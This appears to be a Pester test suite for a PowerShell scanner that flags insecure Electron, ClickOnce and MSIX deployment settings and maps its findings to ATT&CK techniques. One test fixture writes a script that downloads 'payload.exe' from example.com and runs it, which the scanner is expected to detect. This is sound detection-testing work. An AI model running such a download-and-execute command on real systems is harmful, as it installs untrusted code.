Import-Module "$PSScriptRoot\..\TCPK.psd1" -Force -ErrorAction Stop

Describe 'WDAC bypass check (electron.wdac-bypass)' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'wdac-electron'
        New-Item $tmp -ItemType Directory -Force | Out-Null
        New-Item (Join-Path $tmp 'resources') -ItemType Directory -Force | Out-Null
        New-Item (Join-Path $tmp 'resources\app') -ItemType Directory -Force | Out-Null
        # create marker files so isElectron triggers
        [IO.File]::WriteAllText((Join-Path $tmp 'electron.exe'), 'stub')
        [IO.File]::WriteAllText((Join-Path $tmp 'resources\app\main.js'), 'console.log("hello")')
    }
    It 'detects Electron marker and reaches WDAC check without error' {
        # smoke test: the cmdlet runs without throwing on a stub dir
        { Test-TcpkElectron -Path $tmp -ErrorAction Stop } | Should -Not -Throw
    }
}

Describe 'Squirrel updater detection (electron.squirrel-updater)' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'squirrel-app'
        New-Item $tmp -ItemType Directory -Force | Out-Null
        # create Electron markers
        [IO.File]::WriteAllText((Join-Path $tmp 'electron.exe'), 'stub')
        New-Item (Join-Path $tmp 'resources') -ItemType Directory -Force | Out-Null
        # create Update.exe (Squirrel marker)
        [IO.File]::WriteAllText((Join-Path $tmp 'Update.exe'), 'stub-squirrel')
    }
    It 'emits electron.squirrel-updater finding' {
        $findings = @(Test-TcpkElectron -Path $tmp)
        $sq = $findings | Where-Object { $_.RuleId -eq 'electron.squirrel-updater' }
        $sq | Should -Not -BeNullOrEmpty
        $sq.Severity | Should -Be 'LOW'
        $sq.Confidence | Should -Be 'Inferred'
    }
}

Describe 'electron-updater CVE-2024-39698 detection' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'eu-vuln'
        New-Item $tmp -ItemType Directory -Force | Out-Null
        [IO.File]::WriteAllText((Join-Path $tmp 'electron.exe'), 'stub')
        New-Item (Join-Path $tmp 'resources') -ItemType Directory -Force | Out-Null
        $pkg = @{
            name = 'test-app'
            dependencies = @{ 'electron-updater' = '^5.3.0' }
        }
        [IO.File]::WriteAllText(
            (Join-Path $tmp 'package.json'),
            ($pkg | ConvertTo-Json -Depth 5),
            (New-Object Text.UTF8Encoding $false)
        )
    }
    It 'flags vulnerable electron-updater < 6.3.0' {
        $findings = @(Test-TcpkElectron -Path $tmp)
        $eu = $findings | Where-Object { $_.RuleId -eq 'electron.updater-sig-bypass' }
        $eu | Should -Not -BeNullOrEmpty
        $eu.Severity | Should -Be 'HIGH'
        $eu.Evidence | Should -BeLike '*electron-updater*'
    }
}

Describe 'electron-updater safe version' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'eu-safe'
        New-Item $tmp -ItemType Directory -Force | Out-Null
        [IO.File]::WriteAllText((Join-Path $tmp 'electron.exe'), 'stub')
        New-Item (Join-Path $tmp 'resources') -ItemType Directory -Force | Out-Null
        $pkg = @{
            name = 'test-app'
            dependencies = @{ 'electron-updater' = '^6.3.1' }
        }
        [IO.File]::WriteAllText(
            (Join-Path $tmp 'package.json'),
            ($pkg | ConvertTo-Json -Depth 5),
            (New-Object Text.UTF8Encoding $false)
        )
    }
    It 'does NOT flag electron-updater >= 6.3.0' {
        $findings = @(Test-TcpkElectron -Path $tmp)
        $eu = $findings | Where-Object { $_.RuleId -eq 'electron.updater-sig-bypass' }
        $eu | Should -BeNullOrEmpty
    }
}

Describe 'Auto-updater HTTP feed URL detection' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'update-http'
        New-Item $tmp -ItemType Directory -Force | Out-Null
        [IO.File]::WriteAllText((Join-Path $tmp 'electron.exe'), 'stub')
        New-Item (Join-Path $tmp 'resources') -ItemType Directory -Force | Out-Null
        $js = @'
const { autoUpdater } = require('electron-updater');
autoUpdater.setFeedURL({ url: 'http://updates.example.com/feed' });
autoUpdater.checkForUpdates();
'@
        [IO.File]::WriteAllText((Join-Path $tmp 'main.js'), $js)
    }
    It 'flags HTTP auto-updater feed URL' {
        $findings = @(Test-TcpkElectron -Path $tmp)
        $uf = $findings | Where-Object { $_.RuleId -eq 'electron.update-http' }
        $uf | Should -Not -BeNullOrEmpty
        $uf.Severity | Should -Be 'HIGH'
    }
}

Describe 'ClickOnce HTTP deployment detection' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'clickonce'
        New-Item $tmp -ItemType Directory -Force | Out-Null
        $appref = 'http://insecure.example.com/app.application#SomeApp, Culture=neutral, PublicKeyToken=abc123'
        [IO.File]::WriteAllText((Join-Path $tmp 'MyApp.appref-ms'), $appref)
    }
    It 'flags .appref-ms with HTTP deployment URL' {
        $findings = @(Test-TcpkClickOnce -Path $tmp)
        $co = $findings | Where-Object { $_.RuleId -eq 'clickonce.http-deployment' }
        $co | Should -Not -BeNullOrEmpty
        $co.Severity | Should -Be 'HIGH'
        $co.Evidence | Should -BeLike '*http://*'
    }
}

Describe 'ClickOnce HTTPS deployment (info only)' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'clickonce-https'
        New-Item $tmp -ItemType Directory -Force | Out-Null
        $appref = 'https://secure.example.com/app.application#SomeApp, Culture=neutral'
        [IO.File]::WriteAllText((Join-Path $tmp 'Safe.appref-ms'), $appref)
    }
    It 'emits INFO for HTTPS deployment' {
        $findings = @(Test-TcpkClickOnce -Path $tmp)
        $co = $findings | Where-Object { $_.RuleId -eq 'clickonce.deployment-present' }
        $co | Should -Not -BeNullOrEmpty
        $co.Severity | Should -Be 'INFO'
    }
}

Describe 'ClickOnce manifest HTTP codeBase' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'clickonce-manifest'
        New-Item $tmp -ItemType Directory -Force | Out-Null
        $manifest = @'
<?xml version="1.0" encoding="utf-8"?>
<asmv1:assembly xmlns="urn:schemas-microsoft-com:asm.v1" xmlns:asmv1="urn:schemas-microsoft-com:asm.v1" xmlns:asmv2="urn:schemas-microsoft-com:asm.v2">
  <assemblyIdentity name="TestApp.application" version="1.0.0.0" />
  <deployment install="true">
    <subscription>
      <update>
        <expiration maximumAge="0" unit="days" />
      </update>
    </subscription>
    <deploymentProvider codebase="http://deploy.example.com/TestApp.application" />
  </deployment>
</asmv1:assembly>
'@
        [IO.File]::WriteAllText((Join-Path $tmp 'TestApp.application'), $manifest)
    }
    It 'flags HTTP codeBase in ClickOnce manifest' {
        $findings = @(Test-TcpkClickOnce -Path $tmp)
        $co = $findings | Where-Object { $_.RuleId -eq 'clickonce.manifest-http' }
        $co | Should -Not -BeNullOrEmpty
        $co.Severity | Should -Be 'HIGH'
    }
}

Describe 'ClickOnce FullTrust without signing' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'clickonce-ft'
        New-Item $tmp -ItemType Directory -Force | Out-Null
        $manifest = @'
<?xml version="1.0" encoding="utf-8"?>
<asmv1:assembly xmlns="urn:schemas-microsoft-com:asm.v1" xmlns:asmv1="urn:schemas-microsoft-com:asm.v1" xmlns:asmv2="urn:schemas-microsoft-com:asm.v2">
  <assemblyIdentity name="TestApp.exe" version="1.0.0.0" />
  <entryPoint xmlns="urn:schemas-microsoft-com:asm.v2"><commandLine file="TestApp.exe" parameters="" /></entryPoint>
  <trustInfo xmlns="urn:schemas-microsoft-com:asm.v2">
    <security>
      <applicationRequestMinimum>
        <PermissionSet Unrestricted="true" />
      </applicationRequestMinimum>
    </security>
  </trustInfo>
</asmv1:assembly>
'@
        [IO.File]::WriteAllText((Join-Path $tmp 'TestApp.exe.manifest'), $manifest)
    }
    It 'flags FullTrust without publisher identity as HIGH' {
        $findings = @(Test-TcpkClickOnce -Path $tmp)
        $ft = $findings | Where-Object { $_.RuleId -eq 'clickonce.full-trust' }
        $ft | Should -Not -BeNullOrEmpty
        $ft.Severity | Should -Be 'HIGH'
    }
}

Describe 'ClickOnce origins, hashes and look-alikes' {
    BeforeAll {
        $script:CoNo = 0
        function New-CoDir {
            param([string]$Name, [string]$Text, [Text.Encoding]$Encoding = (New-Object Text.UTF8Encoding $false))
            $script:CoNo++
            $dir = Join-Path $TestDrive "co$($script:CoNo)"
            New-Item $dir -ItemType Directory -Force | Out-Null
            [IO.File]::WriteAllText((Join-Path $dir $Name), $Text, $Encoding)
            $dir
        }
        # A manifest as Visual Studio writes it: default namespace asm.v2, root in asm.v1.
        function Get-CoManifest {
            param([string]$Body, [switch]$Signed)
            $sig = ''
            if ($Signed) { $sig = '<Signature Id="StrongNameSignature" xmlns="http://www.w3.org/2000/09/xmldsig#"><SignatureValue>x</SignatureValue></Signature>' }
            '<?xml version="1.0" encoding="utf-8"?><asmv1:assembly manifestVersion="1.0" xmlns="urn:schemas-microsoft-com:asm.v2" xmlns:asmv1="urn:schemas-microsoft-com:asm.v1">' +
                "$Body$sig</asmv1:assembly>"
        }
        $script:CoHash = '<hash><DigestValue xmlns="http://www.w3.org/2000/09/xmldsig#">x</DigestValue></hash>'
        $script:CoEntry = '<application /><entryPoint><commandLine file="App.exe" parameters="" /></entryPoint>'
        # Drive Z is a mapped share.
        function Invoke-Co {
            param([string]$Path)
            InModuleScope TCPK -Parameters @{ d = $Path } {
                param($d)
                Mock Get-TcpkDosDeviceMap { [pscustomobject]@{ Ok = $true; Error = ''; Drives = @{ C = '\Device\HarddiskVolume3'; Z = '\Device\LanmanRedirector\;Z:0000000000012345\files\apps' } } }
                Test-TcpkClickOnce -Path $d
            }
        }
        function Get-CoLine { param($Findings) @($Findings | ForEach-Object { "$($_.RuleId) $($_.Severity) $($_.Confidence)" }) }
    }
    It 'a shortcut to <Url>: <Want>' -ForEach @(
        @{ Url = '\\files\apps\App.application'; Want = 'clickonce.unc-deployment MEDIUM Inferred'; Origin = 'unc' }
        @{ Url = 'file://files/apps/App.application'; Want = 'clickonce.unc-deployment MEDIUM Inferred'; Origin = 'unc' }
        @{ Url = 'file://files@SSL/apps/App.application'; Want = 'clickonce.unc-deployment MEDIUM Inferred'; Origin = 'webdav' }
        @{ Url = 'file:///Z:/App.application'; Want = 'clickonce.unc-deployment MEDIUM Inferred'; Origin = 'mapped-network' }
        @{ Url = 'file:///C:/Deploy/App.application'; Want = 'clickonce.deployment-present INFO Confirmed'; Origin = '' }
        @{ Url = 'HTTPS://example.com/App.application'; Want = 'clickonce.deployment-present INFO Confirmed'; Origin = '' }
        @{ Url = 'http://example.com/App.application'; Want = 'clickonce.http-deployment HIGH Confirmed'; Origin = '' }
    ) {
        # Windows writes these shortcuts as UTF-16.
        $r = @(Invoke-Co (New-CoDir 'App.appref-ms' "$Url#App.application, Culture=neutral, PublicKeyToken=0011223344556677" ([Text.Encoding]::Unicode)))
        Get-CoLine $r | Should -Be @($Want)
        if ($Origin) { $r[0].Evidence | Should -BeLike "*origin=$Origin;*share-acl=not-measured" }
    }
    It 'reads every codebase, not only the first' {
        $body = '<deployment install="true"><deploymentProvider codebase="https://example.com/App.application" /></deployment>' +
            "<dependency><dependentAssembly dependencyType=`"install`" codebase=`"http://example.com/v1/App.exe.manifest`">$($script:CoHash)</dependentAssembly></dependency>" +
            "<dependency><dependentAssembly dependencyType=`"install`" codebase=`"file://files/apps/Lib.dll`">$($script:CoHash)</dependentAssembly></dependency>"
        $r = @(Invoke-Co (New-CoDir 'App.application' (Get-CoManifest $body)))
        Get-CoLine $r | Should -Be @('clickonce.manifest-http HIGH Confirmed', 'clickonce.unc-deployment MEDIUM Inferred')
        $r[0].Evidence | Should -Be 'codebase=http://example.com/v1/App.exe.manifest; count=1'
        $r[1].Evidence | Should -BeLike 'codebase=file://files/apps/Lib.dll; count=1; origin=unc; server=files; share=apps; manifest=deployment; signature=absent; share-acl=not-measured'
    }
    It 'reports nothing for a signed deployment with relative codebases and hashes' {
        $body = '<deployment install="true"><deploymentProvider codebase="https://example.com/App.application" /></deployment>' +
            "<dependency><dependentAssembly dependencyType=`"install`" codebase=`"v1\App.exe.manifest`">$($script:CoHash)</dependentAssembly></dependency>"
        @(Invoke-Co (New-CoDir 'App.application' (Get-CoManifest $body -Signed))).Count | Should -Be 0
    }
    It 'a file without a hash in a manifest that is <Case>: <Want>' -ForEach @(
        @{ Case = 'signed'; Signed = $true; Want = 'clickonce.unhashed-file LOW Inferred' }
        @{ Case = 'not signed'; Signed = $false; Want = '' }
    ) {
        $body = $script:CoEntry + '<dependency><dependentAssembly dependencyType="preRequisite"><assemblyIdentity name="Microsoft.Windows.CommonLanguageRuntime" version="4.0.30319.0" /></dependentAssembly></dependency>' +
            "<dependency><dependentAssembly dependencyType=`"install`" codebase=`"App.exe`">$($script:CoHash)</dependentAssembly></dependency>" +
            "<dependency><dependentAssembly dependencyType=`"install`" codebase=`"Lib.dll`" /></dependency><file name=`"a.ico`">$($script:CoHash)</file><file name=`"settings.xml`" />"
        $r = @(Invoke-Co (New-CoDir 'App.exe.manifest' (Get-CoManifest $body -Signed:$Signed)))
        "$(@(Get-CoLine $r) -join ',')" | Should -Be $Want
        if ($Want) { $r[0].Evidence | Should -Be 'unhashed=Lib.dll, settings.xml; count=2; manifest=application; signature=present' }
    }
    It 'leaves out the manifest of an ordinary Windows program' {
        # What Visual Studio offers as app.manifest, with the trust section it adds for CAS settings.
        $m = '<?xml version="1.0" encoding="utf-8"?><assembly manifestVersion="1.0" xmlns="urn:schemas-microsoft-com:asm.v1"><assemblyIdentity version="1.0.0.0" name="MyApplication.app"/>' +
            '<!-- entryPoint and deployment do not occur in such a manifest -->' +
            '<trustInfo xmlns="urn:schemas-microsoft-com:asm.v2"><security><applicationRequestMinimum><PermissionSet class="System.Security.PermissionSet" version="1" Unrestricted="true" ID="Custom" SameSite="site" /></applicationRequestMinimum></security></trustInfo>' +
            '<application xmlns="urn:schemas-microsoft-com:asm.v3"><windowsSettings><dpiAware xmlns="http://schemas.microsoft.com/SMI/2005/WindowsSettings">true</dpiAware></windowsSettings></application>' +
            '<dependency><dependentAssembly><assemblyIdentity type="win32" name="Microsoft.Windows.Common-Controls" version="6.0.0.0" /></dependentAssembly></dependency></assembly>'
        @(Invoke-Co (New-CoDir 'App.exe.manifest' $m)).Count | Should -Be 0
    }
    It 'says signed=True for a signed manifest that asks for full trust' {
        $body = $script:CoEntry + '<trustInfo><security><applicationRequestMinimum><PermissionSet Unrestricted="true" ID="Custom" /></applicationRequestMinimum></security></trustInfo>'
        $r = @(Invoke-Co (New-CoDir 'App.exe.manifest' (Get-CoManifest $body -Signed)))
        Get-CoLine $r | Should -Be @('clickonce.full-trust MEDIUM Confirmed')
        $r[0].Evidence | Should -BeLike '*signed=True'
    }
    It 'names a manifest that is not well-formed' {
        $r = @(Invoke-Co (New-CoDir 'App.application' '<assembly xmlns="urn:schemas-microsoft-com:asm.v1"><deployment></assembly>'))
        Get-CoLine $r | Should -Be @('clickonce.manifest-unread INFO Skipped')
        $r[0].Evidence | Should -BeLike '*App.application (not well-formed XML)'
    }
    It 'records the place where the time budget ran out' {
        $dir = New-CoDir 'App.appref-ms' 'http://example.com/App.application#App'
        InModuleScope TCPK -Parameters @{ d = $dir } {
            param($d)
            Mock Test-TcpkCheckBudgetExpired { $true }
            Mock Add-TcpkScanSkip { }
            @(Test-TcpkClickOnce -Path $d).Count | Should -Be 0
            Should -Invoke Add-TcpkScanSkip -Times 1 -Exactly -ParameterFilter { $Kind -eq 'BudgetStopped' }
        }
    }
}

Describe 'MSIX PSF script detection' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'msix-psf'
        New-Item $tmp -ItemType Directory -Force | Out-Null
        $psfConfig = @{
            applications = @(
                @{
                    id = 'App'
                    executable = 'PsfLauncher64.exe'
                    startScript = @{
                        scriptPath = 'StartingScript.ps1'
                        runInVirtualEnvironment = $false
                        waitForScriptToFinish = $true
                    }
                }
            )
        }
        [IO.File]::WriteAllText(
            (Join-Path $tmp 'config.json'),
            ($psfConfig | ConvertTo-Json -Depth 5),
            (New-Object Text.UTF8Encoding $false)
        )
        $dangerScript = @'
Invoke-WebRequest -Uri "https://example.com/payload.exe" -OutFile "$env:TEMP\p.exe"
Start-Process "$env:TEMP\p.exe"
'@
        [IO.File]::WriteAllText((Join-Path $tmp 'StartingScript.ps1'), $dangerScript)
    }
    It 'detects PSF startScript' {
        $findings = @(Test-TcpkMsixPsf -Path $tmp)
        $ss = $findings | Where-Object { $_.RuleId -eq 'msix.psf-startScript' }
        $ss | Should -Not -BeNullOrEmpty
        $ss.Severity | Should -Be 'MEDIUM'
    }
    It 'flags dangerous operations in PSF script' {
        $findings = @(Test-TcpkMsixPsf -Path $tmp)
        $d = $findings | Where-Object { $_.RuleId -eq 'msix.psf-script-dangerous' }
        $d | Should -Not -BeNullOrEmpty
        $d.Severity | Should -Be 'HIGH'
        $d.Evidence | Should -BeLike '*network-download*'
        $d.Evidence | Should -BeLike '*process-spawn*'
    }
}

Describe 'MSIX PSF fixup DLLs' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'msix-fixups'
        New-Item $tmp -ItemType Directory -Force | Out-Null
        $psfConfig = @{
            applications = @(
                @{
                    id = 'App'
                    executable = 'PsfLauncher64.exe'
                    fixups = @(
                        @{ dll = 'FileRedirectionFixup64.dll'; config = @{} }
                        @{ dll = 'RegLegacyFixups64.dll'; config = @{} }
                    )
                }
            )
        }
        [IO.File]::WriteAllText(
            (Join-Path $tmp 'config.json'),
            ($psfConfig | ConvertTo-Json -Depth 5),
            (New-Object Text.UTF8Encoding $false)
        )
    }
    It 'lists fixup DLLs' {
        $findings = @(Test-TcpkMsixPsf -Path $tmp)
        $fx = $findings | Where-Object { $_.RuleId -eq 'msix.psf-fixup-dlls' }
        $fx | Should -Not -BeNullOrEmpty
        $fx.Evidence | Should -BeLike '*FileRedirectionFixup*'
    }
}

Describe 'MSIX PSF runFullTrust + PSF combination' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'msix-fulltrust'
        New-Item $tmp -ItemType Directory -Force | Out-Null
        $psfConfig = @{
            applications = @(
                @{
                    id = 'App'
                    executable = 'PsfLauncher64.exe'
                    startScript = @{ scriptPath = 'Start.ps1' }
                }
            )
        }
        [IO.File]::WriteAllText(
            (Join-Path $tmp 'config.json'),
            ($psfConfig | ConvertTo-Json -Depth 5),
            (New-Object Text.UTF8Encoding $false)
        )
        [IO.File]::WriteAllText((Join-Path $tmp 'Start.ps1'), 'Write-Host "starting"')
        $manifest = @'
<?xml version="1.0" encoding="utf-8"?>
<Package xmlns="http://schemas.microsoft.com/appx/manifest/foundation/windows10" xmlns:rescap="http://schemas.microsoft.com/appx/manifest/foundation/windows10/restrictedcapabilities">
  <Identity Name="TestApp" Publisher="CN=Test" Version="1.0.0.0" />
  <Capabilities>
    <rescap:Capability Name="runFullTrust" />
  </Capabilities>
</Package>
'@
        [IO.File]::WriteAllText((Join-Path $tmp 'AppxManifest.xml'), $manifest)
    }
    It 'flags runFullTrust + PSF as HIGH' {
        $findings = @(Test-TcpkMsixPsf -Path $tmp)
        $ft = $findings | Where-Object { $_.RuleId -eq 'msix.psf-full-trust' }
        $ft | Should -Not -BeNullOrEmpty
        $ft.Severity | Should -Be 'HIGH'
    }
}

Describe 'ATT&CK and Category mappings for new RuleIds' {
    It 'maps appdomain.* to T1574.014' {
        $tech = & (Get-Module TCPK) { Get-TcpkAttackTechnique -RuleId 'appdomain.config-writable' }
        $tech | Should -Not -BeNullOrEmpty
        ($tech -join ' ') | Should -BeLike '*T1574*'
    }
    It 'maps electron.wdac-bypass to T1218' {
        $tech = & (Get-Module TCPK) { Get-TcpkAttackTechnique -RuleId 'electron.wdac-bypass' }
        $tech | Should -Not -BeNullOrEmpty
        ($tech -join ' ') | Should -BeLike '*T1218*'
    }
    It 'maps electron.updater-sig-bypass to T1195' {
        $tech = & (Get-Module TCPK) { Get-TcpkAttackTechnique -RuleId 'electron.updater-sig-bypass' }
        $tech | Should -Not -BeNullOrEmpty
        ($tech -join ' ') | Should -BeLike '*T1195*'
    }
    It 'maps clickonce.* to T1195' {
        $tech = & (Get-Module TCPK) { Get-TcpkAttackTechnique -RuleId 'clickonce.http-deployment' }
        $tech | Should -Not -BeNullOrEmpty
        ($tech -join ' ') | Should -BeLike '*T1195*'
    }
    It 'maps msix.psf* to T1059.001' {
        $tech = & (Get-Module TCPK) { Get-TcpkAttackTechnique -RuleId 'msix.psf-startScript' }
        $tech | Should -Not -BeNullOrEmpty
        ($tech -join ' ') | Should -BeLike '*T1059*'
    }
    It 'category maps appdomain.* to Platform Interaction' {
        $ctrl = & (Get-Module TCPK) { Get-TcpkCategoryList -RuleId 'appdomain.manager-configured' }
        $ctrl | Should -Not -BeNullOrEmpty
        ($ctrl -join ' ') | Should -BeLike '*Platform Interaction*'
    }
    It 'category maps clickonce.* to Network Communication' {
        $ctrl = & (Get-Module TCPK) { Get-TcpkCategoryList -RuleId 'clickonce.manifest-http' }
        $ctrl | Should -Not -BeNullOrEmpty
        ($ctrl -join ' ') | Should -BeLike '*Network Communication*'
    }
    It 'category maps msix.psf* to Platform Interaction' {
        $ctrl = & (Get-Module TCPK) { Get-TcpkCategoryList -RuleId 'msix.psf-full-trust' }
        $ctrl | Should -Not -BeNullOrEmpty
        ($ctrl -join ' ') | Should -BeLike '*Platform Interaction*'
    }
}

Describe 'No-op on empty directories' {
    BeforeAll {
        $tmp = Join-Path $TestDrive 'empty-dir'
        New-Item $tmp -ItemType Directory -Force | Out-Null
    }
    It 'Test-TcpkClickOnce returns nothing on empty dir' {
        $findings = @(Test-TcpkClickOnce -Path $tmp)
        $findings.Count | Should -Be 0
    }
    It 'Test-TcpkMsixPsf returns nothing on empty dir' {
        $findings = @(Test-TcpkMsixPsf -Path $tmp)
        $findings.Count | Should -Be 0
    }
}
